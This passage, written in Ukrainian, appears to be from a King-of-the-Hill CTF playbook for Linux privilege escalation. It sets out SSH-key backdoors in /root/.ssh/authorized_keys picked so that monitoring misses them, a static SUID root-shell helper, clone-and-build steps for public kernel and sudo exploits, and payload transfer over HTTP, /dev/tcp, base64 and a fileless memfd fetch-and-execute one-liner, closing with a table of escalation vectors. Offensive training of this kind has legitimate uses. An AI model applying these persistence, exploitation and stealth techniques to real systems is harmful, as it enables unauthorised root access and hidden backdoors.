mkdir -p /root/.ssh && cat /tmp/k.pub >> /root/.ssh/authorized_keys && chmod 600 /root/.ssh/authorized_keys
# 3 — запасний вхід, який переживе зміну пароля root і закриття діри.
#     Ключ кращий за SUID-копію bash: новий SUID у /tmp моніторинг бачить
#     одразу, а ключ у /root/.ssh — ні (і він не ламає нічого, якщо правила
#     групи забороняють бекдори):
ssh-keygen -t ed25519 -N '' -f /root/.kc/emergency -q 2>/dev/null
cat /root/.kc/emergency.pub >> /root/.ssh/authorized_keys
# 4 — перевірити стан гори й замків (права, атрибути, ACL)
lsattr /root/king.txt; getfacl /root/king.txt 2>/dev/null; stat -c '%a %U:%G %y' /root/king.txt
VEC=sudo-find; F=/usr/bin/find       # ← підстав свій вектор і шлях
printf '%s\n' "$(date -Is) vector=$VEC file=$F" >> /root/.koth-log
```
> `⚠ бан:` ніколи не став `chmod 000` або deny-ACL на `/root/king.txt` і не видаляй/перейменовуй файл (правила 3.3, 3.7) — це блокує читання скоринг-ботом платформи і призведе до штрафу чи анулювання 30% балів. Захист файлу дозволено ТІЛЬКИ через `chattr +i`/`+a` або фоновий демон-перезаписувач. **Права й власника файлу не чіпай взагалі** (жодного `chmod`/`chown`/`attrib`) — вони належать організаторам; наш kit свідомо їх не змінює й лише гарантує вміст.

> `⚠ бан:` заборонено запускати нескінченні цикли вибивання суперників (`while true; pkill...`) — правила 3.3, 3.5, 3.9 (DoS і ризик крашу платформи). Дозволено лише одноразовий точковий кік неавторизованої сесії суперника (`pkill -KILL -t pts/X` або `loginctl terminate-session`) ОДРАЗУ після усунення точки входу.

Далі — persistence, моніторинг і вибивання: довідник §12 і §14 (там `kingd`/`kingguard`, `w`, `ss -tnp`, `pkill -t`). Не витрачай етап на повторне винайдення.

---

## Додаток A. Прапорці на шляху privesc

| Де | Як дістатись БЕЗ root | Коментар |
|---|---|---|
| `/root/flag*.txt`, `/root/*.txt` | SUID-читання (§2.2), `cap_dac_read_search` (§6) | найчастіша позиція |
| `/home/<user>/flag*` | звичайне читання | забери на foothold |
| `/var/backups/*.gz`, дампи БД | читання + `tar -tzf` | там же й креди |
| таблиці MySQL/Postgres | `mysql -u root` (часто без пароля) | прапорець буває в `flags`-таблиці |
| `/var/www/html/flag*`, uploads | веб-доступ | інколи лише через LFI |
| `/usr/games/flag`, `/usr/local/games/flag`, `/geama/flag` | звичайне читання | **THM Fortune**: орги кладуть прапорці в ігрові теки — їх ніхто не перевіряє |
| `~/.local/games`, `/opt/games`, `/var/games` | звичайне читання | той самий патерн «десь поза очевидним» |
| env root-процесів | `cap_sys_ptrace` / root | `/proc/PID/environ` |
| docker-volume / контейнер | група docker (§8) | `/mnt/var/...` |
| `/root/.ssh/id_rsa` | SUID `cp`/`tar` | ключ = повторний root |

> `⚠ бан:` прапорці не можна **змінювати чи видаляти** (3.3). Читаєш → надсилаєш `bestCTF{...}` на платформу.

---

## Додаток B. Офлайн-набір у `~/ctf/tools` на Kali

На цілі інтернету нема. Збери заздалегідь; перевіряй `file` → `ELF 64-bit ... statically linked`.

```bash
# [KALI] база: статика, яка обходить будь-який LD_PRELOAD-руткіт
sudo apt install -y busybox-static gcc musl-tools socat netcat-traditional
cp /bin/busybox ~/ctf/tools/busybox                 # Debian: busybox-static → /bin/busybox
# свій SUID-хелпер, який не залежить від glibc цілі:
musl-gcc -static -O2 -o ~/ctf/tools/rb -x c - <<'EOF'
#include <unistd.h>
int main(void){ setgid(0); setuid(0); execl("/bin/sh","sh","-p",(char*)0); return 0; }
EOF
```

```bash
# [KALI] enum і моніторинг
wget -O ~/ctf/tools/linpeas.sh https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
wget -O ~/ctf/tools/pspy64   https://github.com/DominicBreuker/pspy/releases/download/v1.2.0/pspy64
wget -O ~/ctf/tools/lse.sh   https://raw.githubusercontent.com/diego-treitos/linux-smart-enumeration/master/lse.sh
git clone --depth 1 https://github.com/liamg/traitor ~/ctf/tools/traitor     # traitor -a: автоматичний перебір багатьох векторів
sudo apt install -y exploitdb && searchsploit -u
```

```bash
# [KALI] PoC під конкретні CVE (кожен — окрема тека)
git clone --depth 1 https://github.com/ly4k/PwnKit ~/ctf/tools/pwnkit
git clone --depth 1 https://github.com/blasty/CVE-2021-3156 ~/ctf/tools/samedit && make -C ~/ctf/tools/samedit
git clone --depth 1 https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits ~/ctf/tools/dirtypipe \
  && bash ~/ctf/tools/dirtypipe/compile.sh
git clone --depth 1 https://github.com/pr0v3rbs/CVE-2025-32463_chwoot ~/ctf/tools/chwoot   # script-only, без збірки
git clone --depth 1 https://github.com/whotwagner/logrotten ~/ctf/tools/logrotten && gcc -o ~/ctf/tools/logrotten/logrotten ~/ctf/tools/logrotten/logrotten.c
# CVE-2024-1086: бери ГОТОВИЙ бінарник (не компілюй під ціль)
wget -O ~/ctf/tools/cve-2024-1086 https://github.com/Notselwyn/CVE-2024-1086/releases/download/v1.0.0/exploit
chmod +x ~/ctf/tools/cve-2024-1086 ~/ctf/tools/pspy64 ~/ctf/tools/linpeas.sh ~/ctf/tools/lse.sh
```
> `⚠ бан:` `cve-2024-1086` навмисно валить ядро після відпрацювання (див. §9). Мати — так; застосовувати на живій горі — крайній випадок.

```bash
# [KALI] контейнерні образи для lxd/docker-векторів (без інтернету на цілі)
wget -O ~/ctf/tools/alpine-minirootfs.tar.gz https://dl-cdn.alpinelinux.org/alpine/v3.20/releases/x86_64/alpine-minirootfs-3.20.3-x86_64.tar.gz
curl -fsSL https://raw.githubusercontent.com/saghul/lxd-alpine-builder/master/build-alpine -o ~/ctf/tools/build-alpine
# build-alpine виконуй заздалегідь (потрібна мережа) → отримаєш alpine-v3.*-x86_64-*.tar.gz для lxc image import
```

Передача на ціль (обирай за ситуацією):

```bash
# [KALI] 1) HTTP — найшвидше, коли є curl/wget на цілі
cd ~/ctf/tools && python3 -m http.server 80
# [ЦІЛЬ]
curl -s http://10.8.<G>.x/busybox -o /tmp/busybox && chmod +x /tmp/busybox

# [KALI] 2) без curl/wget — через /dev/tcp з базовими утилітами
# [ЦІЛЬ]
exec 3<>/dev/tcp/10.8.<G>.x/80; printf 'GET /busybox HTTP/1.0\r\nHost: x\r\n\r\n' >&3; \
  sed '1,/^\r$/d' <&3 > /tmp/busybox; exec 3<&-; chmod +x /tmp/busybox

# 3) base64 (працює навіть у веб-shell з обмеженим набором команд)
# [KALI] base64 -w0 ~/ctf/tools/rb > rb.b64
# B64 = вміст файлу rb.b64 з Kali
# [ЦІЛЬ]
echo '<B64>' | base64 -d > /tmp/rb && chmod +x /tmp/rb

# 4) fileless (memfd) — коли заборонено писати на диск
# [ЦІЛЬ] perl -e 'require qw/syscall.ph/; my $fd=syscall(SYS_memfd_create,"m",0); system "curl -s http://10.8.<G>.x/rb >&$fd"; exec {"/proc/$$/fd/$fd"} "memfd";'
```

---

## Швидкий чекліст після кожного етапу (машина перезавантажується між етапами)

1. `whoami` ≠ `cortis` — ти взагалі на цілі, а не в себе.
2. Мій shell стабільний: `python3 -c 'import pty;pty.spawn("/bin/bash")'`, `Ctrl+Z`, `stty raw -echo; fg`.
3. `sudo -n -l` — заново (конфіг міг змінитись оргівським reset-скриптом).
4. `uname -r` + `sudo -V` — версії інші, ніж на попередньому етапі → CVE переобрати.
5. `find /opt /home /usr/local -perm -4000` — кастомні бінарники щоразу нові.
6. `/tmp/busybox` завантажено ПЕРШИМ (0.5 с, і ти не сліпий, якщо конкурент уже з руткітом).
7. `/etc/ld.so.preload` перевірено статикою — на початку етапу й після кожного свого root.
8. `pspy64` запущено у фоні (другий pts) — поки читаєш решту, збирається карта cron.
9. Креди: 3 `grep` по `/var/www /opt /srv` + `ps aux` (cmdline) — найдорожчий швидкий виграш.
10. Знайшов root → `/root/king.txt` ПЕРШИМ, потім `authorized_keys`, потім усе інше.

---

## Підсумкова таблиця (для планування етапу)

| Вектор | Час до root | Помітність | Ризик правил |
|---|---|---|---|
| sudo misconfig (GTFOBins / дозволений скрипт) | 10–60 с | низька (лише auth.log) | немає |
| `/etc/sudoers.d/*` writable | 10–30 с | низька | немає (append) |
| Креди з конфігів/`.env`/cmdline | 30 с – 3 хв | нульова | немає |
| Група `docker`/`lxd` | 30 с – 2 хв | середня (видно новий контейнер) | середня: `⚠` не чіпати чужі контейнери |
| Запис у `/etc/passwd` (SUID/DirtyPipe) | 20–60 с | **висока** (файл кожен читає) | середня: `⚠` тільки append, не ламати логін |
| Cron-скрипт / `/etc/cron.d` writable | ≤60 с | середня (pspy у суперника) | немає, якщо скрипт лишається робочим |
| Wildcard injection (tar/rsync) | ≤60 с | середня | низька (сміттєві файли прибрати) |
| Capabilities (`cap_setuid`/`dac_read_search`) | 1–2 хв | низька | немає |
| SUID кастомний бінарник (PATH/`.so`) | 1–5 хв | низька | немає |
| PATH hijack (SUID/скрипт) | 2–5 хв | низька | немає |
| `/etc/ld.so.preload` (свій руткіт) | 30–90 с | **висока** для того, хто теж статикою | **висока**: `⚠` зламаний `.so` = мертвий sshd (3.3) |
| PwnKit CVE-2021-4034 | 1–3 хв | середня (краш-лог pkexec) | низька (машина жива) |
| DirtyPipe CVE-2022-0847 | 2–5 хв | середня | середня: `⚠` exploit-2 псує SUID-бінарник |
| sudo CVE (Samedit / chwoot / sudoedit) | 2–10 хв | середня | низька |
| GameOver(lay) overlayfs (Ubuntu) | 3–10 хв | низька | низька |
| NFS `no_root_squash` | 3–10 хв | середня (видно монтування) | низька: `⚠` не змінювати exports |
| Чужий руткіт → перехоплення root | 1–5 хв | нульова для тебе | низька: `⚠` видаляти рядок, не файл |
| Вихід з контейнера | 5–15 хв | середня | середня: `⚠` не чіпати `/` хоста |
| Kernel CVE (nf_tables 2024-1086) | 10–30 хв | висока | **критична**: `⚠` panic = вимкнена ціль (3.3) |

**Порядок дій на етапі:** тріаж (§0) → sudo (§1) → креди (§3) → SUID (§2) → writable `/etc` + cron (§4, §5) → групи (§8) → capabilities (§6) → PATH (§7) → і лише потім ядро (§9). Паралельно, у другому вікні: `pspy64` + статичний busybox-детект руткіта (§12).
